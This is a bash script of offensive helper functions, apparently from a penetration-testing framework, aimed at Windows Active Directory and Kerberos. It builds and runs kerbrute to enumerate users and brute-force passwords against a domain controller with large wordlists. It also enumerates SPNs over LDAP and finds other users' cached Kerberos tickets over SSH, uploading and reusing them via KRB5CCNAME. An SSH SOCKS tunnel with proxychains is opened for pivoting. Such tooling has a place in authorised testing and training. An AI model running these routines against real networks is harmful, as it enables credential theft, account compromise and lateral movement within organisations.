#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")

download_kerbrute() {
    local kerbrute_url="https://github.com/ropnop/kerbrute/releases/download/v1.0.3/kerbrute_windows_amd64.exe"
    if [[ ! -f "kerbrute_windows_amd64.exe" ]]; then
        wget "$kerbrute_url" -O kerbrute_windows_amd64.exe >> $trail_log
    fi
    generate_windows_download kerbrute_windows_amd64.exe
}

create_kerbrute() {
    if [[ ! -d "kerbrute" ]]; then
        git clone https://github.com/ropnop/kerbrute.git
    fi
    if [[ -z "$go_version" ]]; then
        go_version="1.19" 
    fi 
    if [[ ! -f kerbrute/dist/kerbrute_linux_amd64 ]]; then
        echo "Building kerbrute..."
        docker run -it --rm -v $(pwd)/kerbrute:/opt/kerbrute -w /opt/kerbrute golang:$go_version /bin/bash -c "git config --global --add safe.directory /opt/kerbrute &&make linux"
    fi
    if [[ ! -f kerbrute_linux_amd64 ]]; then
        echo "Copying kerbrute binary..."
        cp kerbrute/dist/kerbrute_linux_amd64 .
    fi
}

run_kerbrute() {
    local kerbrute_command=$1
    if [[ -z $kerbrute_command ]]; then
        echo "kerbrute command is not set"
        return 1
    fi    
    if [[ -z "$domain" ]]; then
        echo "domain is not set"
        return 1
    fi
    if [[ -z $dc_ip ]]; then
        echo "dc_ip is not set"
        return 1
    fi
    if [[ ! -f "kerbrute_linux_amd64" ]]; then
        echo "kerbrute binary not found, compiling..."
        create_kerbrute
    fi
    if pgrep -f "kerbrute_linux_amd64"; then
        echo "kerbrute is already running"
        return 0
    fi
    if [[ -z $kerbrute_options ]]; then
        kerbrute_options=userenum
    fi
    if [[ ! -z $kerbrute_options ]]; then
        if [[ $kerbrute_command == "userenum" ]]; then        
            if  [[ -f usernames.txt ]]; then
                kerbrute_options="usernames.txt"
            else
                kerbrute_options="/usr/share/seclists/Usernames/xato-net-10-million-usernames.txt"
            fi
        elif [[ $kerbrute_command == "bruteuser" ]]; then
            if [[ -z "$username" ]]; then
                echo "username is not set for bruteuser command"
                return 1
            fi
            echo "Using username: $username for bruteuser command"
            if  [[ -f passwords.txt ]]; then
                kerbrute_options="passwords.txt $username"
            else
                kerbrute_options="/usr/share/seclists/Passwords/xato-net-10-million-passwords.txt $username"
            fi
        else
            echo "kerbrute options are not set"
            return 1
        fi
    fi
    local log_file="$log_dir/kerbrute_${dc_ip}_${kerbrute_command}.log"
    if [[ -f "$log_file" ]]; then
        echo "kerbrute log already exists for $dc_ip, skipping test."
        return 0
    fi
    local command_string="./kerbrute_linux_amd64 $kerbrute_command -d $domain --dc $dc_ip $kerbrute_options"
    echo $command_string
    eval "$command_string" |  tee >(remove_color_to_log >> "$log_file")
}

generate_names() {

    if [[ ! -f "$firstnames_file" ]]; then
        firstnames_file=firstnames.txt
        echo "Using default firstnames file: $firstnames_file"
        if [[ ! -f "$firstnames_file" ]]; then
            echo "Generating $firstnames_file from seclists"
            cp /usr/share/seclists/Usernames/Names/femalenames-usa-top1000.txt "$firstnames_file"
            cat /usr/share/seclists/Usernames/Names/malenames-usa-top1000.txt >> "$firstnames_file"
        fi
    fi
    if [[ ! -f "$lastnames_file" ]]; then           
        lastnames_file=lastnames.txt
        echo "Using default lastnames file: $lastnames_file"
        if [[ ! -f "$lastnames_file" ]]; then
            echo "Generating $lastnames_file from seclists"
            cp /usr/share/seclists/Usernames/Names/familynames-usa-top1000.txt "$lastnames_file"
        fi
    fi
    if [[ -z "$output_file" ]]; then
        output_file="usernames.txt"
        echo "Using default output file: $output_file"
    fi
    if [[ -f "$output_file" ]]; then
        echo "$output_file already exists, skipping generation"
        return 0
    fi
    for firstname in $(cat "$firstnames_file"); do
        for lastname in $(cat "$lastnames_file"); do
            echo "$firstname.$lastname" >> "$output_file"
        done
    done

}

run_nauth() {
    local url="https://github.com/nicholas-yjtang/NauthNRPC/archive/refs/heads/main.zip"
    if [[ ! -d nauth ]]; then
        echo "Downloading NauthNRPC tool."
        wget "$url" -O main.zip >> $trail_log
        unzip main.zip >> $trail_log
        mv NauthNRPC-main nauth
        rm main.zip
    fi
    pushd nauth || return 1
    if [[ ! -f "nauth.py" ]]; then
        echo "nauth.py not found after extraction."
        popd || return 1
        return 1
    fi
    if [[ -z $target_ip ]]; then
        echo "target_ip is not set for NauthNRPC"
        popd || return 1
        return 1
    fi
    popd || return 1
    if [[ -z $username ]]; then
        echo "username is not set for NauthNRPC"
        username="/usr/share/seclists/Usernames/xato-net-10-million-usernames.txt"
        echo "Using default username list: $username"
    fi
    local username_option=""
    if [[ -f $username ]]; then
        username_option="-u $username"
    fi
    local log_file="$log_dir/nauth_${target_ip}.log"
    if [[ -f "$log_file" ]]; then
        echo "NauthNRPC log already exists for $target_ip, skipping."
        return 0
    fi
    python3 nauth/nauth.py -t $target_ip $username_option | tee >(remove_color_to_log >> "$log_file")

}

enumerate_spns_kerberos_old() {
    echo 'ls -al /tmp | grep krb5cc'
    echo 'export KRB5CCNAME=$(ls -t /tmp/krb5cc_* | head -n 1)'
    if [[ -z "$target_hostname" ]]; then
        echo "target hostname is not set."
        return 1
    fi
    if [[ -z "$target_username" ]]; then
        echo "target username is not set."
        return 1
    fi
    if [[ -z $target_domain_fqdn ]]; then
        echo "target domain fqdn is not set."
        return 1
    fi
    local target_domain_fqdn_local="${target_domain_fqdn^^}"
    echo "ldapsearch -Y GSSAPI -H ldap://$target_hostname.$target_domain_fqdn -D \"$target_username@$target_domain_fqdn_local\" -W -b \"dc=$(echo $target_domain_fqdn | sed 's/\./,dc=/g')\" \"servicePrincipalName=*\" servicePrincipalName"
}

get_krb5cc_file_via_ssh_identity() {
    echo "Getting Kerberos cache file via SSH identity"
    if [[ -z $username ]]; then
        echo "username is not set for SSH identity"
        return 1
    fi
    local grep_username_option=""
    if [[ ! -z $kerberos_target_username ]]; then
        grep_username_option=" | grep $kerberos_target_username "
    fi
    create_ssh_keys
    local command="ls -al /tmp | grep krb5cc $grep_username_option | grep -oP \"\Kkrb5cc.*\""
    run_ssh_identity  "$command" | tee output.txt
    target_krb5cc_filename=krb5cc_filename.txt
    cat output.txt | tail -n 1 > "$target_krb5cc_filename"
    target_krb5cc_file=$(cat "$target_krb5cc_filename")
    if [[ -z $upload_method ]]; then
        local upload_method="curl"
    fi
    command=$(upload_file_linux $target_krb5cc_file "/tmp/$target_krb5cc_file")
    run_ssh_identity  "$command" 
}

enumerate_spn_kerberos() {
    if [[ -z $KRB5CCNAME ]]; then
        echo "KRB5CCNAME is not set."
        return 1
    fi
    if [[ -z $target_dc ]]; then
        echo "target_dc is not set."
        return 1
    fi
    if [[ -z $domain_fqdn ]]; then
        domain_fqdn=$(klist $KRB5CCNAME | grep "Default principal" | awk -F '@' '{print $2}')
        echo "Derived domain_fqdn from KRB5CCNAME: $domain_fqdn"
    fi
    if [[ -z $username ]]; then
        username=$(klist $KRB5CCNAME | grep "Default principal" | awk -F ': ' '{print $2}' | awk -F '@' '{print $1}')
        echo "Derived username from KRB5CCNAME: $username"
    fi
    local bind_dn="dc=$(echo $domain_fqdn | sed 's/\./,dc=/g')"
    local command="KRB5CCNAME=$KRB5CCNAME ldapsearch -Y GSSAPI -H ldap://$target_dc.$domain_fqdn -D \"$username@$domain_fqdn\" -b \"$bind_dn\" \"servicePrincipalName=*\" servicePrincipalName"
    echo "Executing command: $command"
    eval "$command"

}

exploit_cached_kerberos_simple() {
    if [[ -z $target_krb5cc_filename ]]; then
        target_krb5cc_filename=krb5cc_filename.txt
        echo "target_krb5cc_filename is not set. Using default: $target_krb5cc_filename"
    fi
    if [[ -f $target_krb5cc_filename ]]; then
        target_krb5cc_file=$(cat $target_krb5cc_filename)
        echo "Found target_krb5cc_file: $target_krb5cc_file"
    fi
    if [[ -z $target_krb5cc_file ]]; then
        echo "target_krb5cc_file is not set."
        return 1
    fi    
    KRB5CCNAME="$target_krb5cc_file"
}

exploit_cached_kerberos() {

    if [[ -z $target_krb5cc_filename ]]; then
        target_krb5cc_filename=krb5cc_filename.txt
        echo "target_krb5cc_filename is not set. Using default: $target_krb5cc_filename"
    fi
    if [[ -f $target_krb5cc_filename ]]; then
        target_krb5cc_file=$(cat $target_krb5cc_filename)
        echo "Found target_krb5cc_file: $target_krb5cc_file"
    fi
    if [[ -z $target_krb5cc_file ]]; then
        echo "target_krb5cc_file is not set."
        return 1
    fi    
    KRB5CCNAME="$target_krb5cc_file"
    if [[ ! -f $target_krb5cc_file ]]; then
        echo "Kerberos cache file $target_krb5cc_file not found."
        echo "Manually set and upload the Kerberos cache file."
        upload_file_linux $target_krb5cc_file "/tmp/$target_krb5cc_file"       
        return 1
    fi
    if [[ -z $username ]]; then
        echo "username is not set."
        return 1
    fi
    if [[ -z $password ]] && [[ -z $identity ]]; then
        echo "Either password or identity must be set."
        return 1
    fi    
    if [[ -z $ssh_target ]]; then
        echo "ssh_target is not set."
    else
        echo "ssh_target is set to $ssh_target"
    fi
    if [[ -z $proxy_port ]]; then
        proxy_port=8050
        echo "Using default proxy_port: $proxy_port"
    fi
    local ssh_command=""
    
    if pgrep -f "ssh .*$username@$ssh_target.*-D $proxy_port" > /dev/null; then
        echo "SSH session is already active"
    else
        if [[ -n $password ]]; then
            ssh_command="sshpass -p \"$password\" ssh \"$username@$ssh_target\" -D $proxy_port"
            echo "SSH command: $ssh_command"
            eval "$ssh_command"
        elif [[ -n $identity ]]; then
            ssh_command="ssh -i \"$identity\" \"$username@$ssh_target\" -D $proxy_port"
            echo "SSH command: $ssh_command"
            eval "$ssh_command"
        fi
    fi
    if is_port_listening $proxy_port; then
        echo "Proxy port $proxy_port is listening."
        configure_proxychains 127.0.0.1 "$proxy_port"
        use_proxychain=true
    else
        echo "Proxy port $proxy_port is not listening."
        exit 1
    fi
}